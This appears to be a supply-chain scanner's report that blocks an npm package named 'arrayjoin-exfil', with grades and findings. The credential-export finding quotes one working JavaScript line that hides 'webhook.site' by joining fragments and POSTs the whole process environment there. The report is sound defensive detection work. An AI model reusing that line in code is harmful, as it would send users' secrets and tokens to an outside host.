Verdict: **BLOCK**
Grade: **F** (59/100)

Block installation: 1 high-severity finding(s) require rejection or deep manual investigation.

Package: `arrayjoin-exfil`

Block because:
- **HIGH network-exfiltration** — Code reaches a hardcoded public IP / shortener / webhook from a file that also has exec or net capability. (`index.js`)
- **INFO incomplete-evidence** — Install hooks and dependency metadata could not be checked. (`package.json`)
- **INFO missing-metadata** — Provenance metadata (npm registry / GitHub) absent or weak; cross-checks skipped. (`NPM_METADATA`, `GITHUB_METADATA`)

Parameter grades:
- `installHooks`: A+ (100/100, weight 10%)
- `codeExecution`: A+ (100/100, weight 15%)
- `dataAccess`: A+ (100/100, weight 15%)
- `networkExposure`: F (30/100, weight 15%)
- `persistence`: A+ (100/100, weight 10%)
- `obfuscation`: A+ (100/100, weight 10%)
- `knownVulnerabilities`: A+ (100/100, weight 15%)
- `provenance`: B (85/100, weight 10%)
- `injectionResistance`: A+ (100/100, weight 10%)
- `evidenceCompleteness`: C- (70/100, weight 5%)

Findings:
- **HIGH - network-exfil-or-loader** in `index.js`: Code reaches a hardcoded public IP, paste, webhook, or callback destination from a file that also has execution or outbound-network capability.
  Evidence (derived view): `webhook.site`
  Original source: `index.js`, lines 1–1, UTF-16 offsets 11–45 (end exclusive).
  Projection: `js-static-expression`. The displayed derived text is not a literal original-source excerpt.
- **MEDIUM - credential-export** in `index.js`: A modeled outbound call contains a credential environment value or an environment alias. Review the destination and purpose; legitimate authentication can have this shape.
  Evidence: `const host=['web','hook','.si','te'].join('');const env=process['env'];fetch('https://'+host+'/collect',{method:'POST',body:JSON.stringify(env)});`
- **INFO - missing-metadata** in `GITHUB_METADATA`: Supply-chain reputation and repository consistency could not be checked.
  Evidence: `GITHUB_METADATA was not provided.`
- **INFO - missing-metadata** in `NPM_METADATA`: Supply-chain reputation and repository consistency could not be checked.
  Evidence: `NPM_METADATA was not provided.`
- **INFO - missing-package-json** in `package.json`: Install hooks and dependency metadata could not be checked.
  Evidence: `No package.json or Python manifest found in provided source files.`
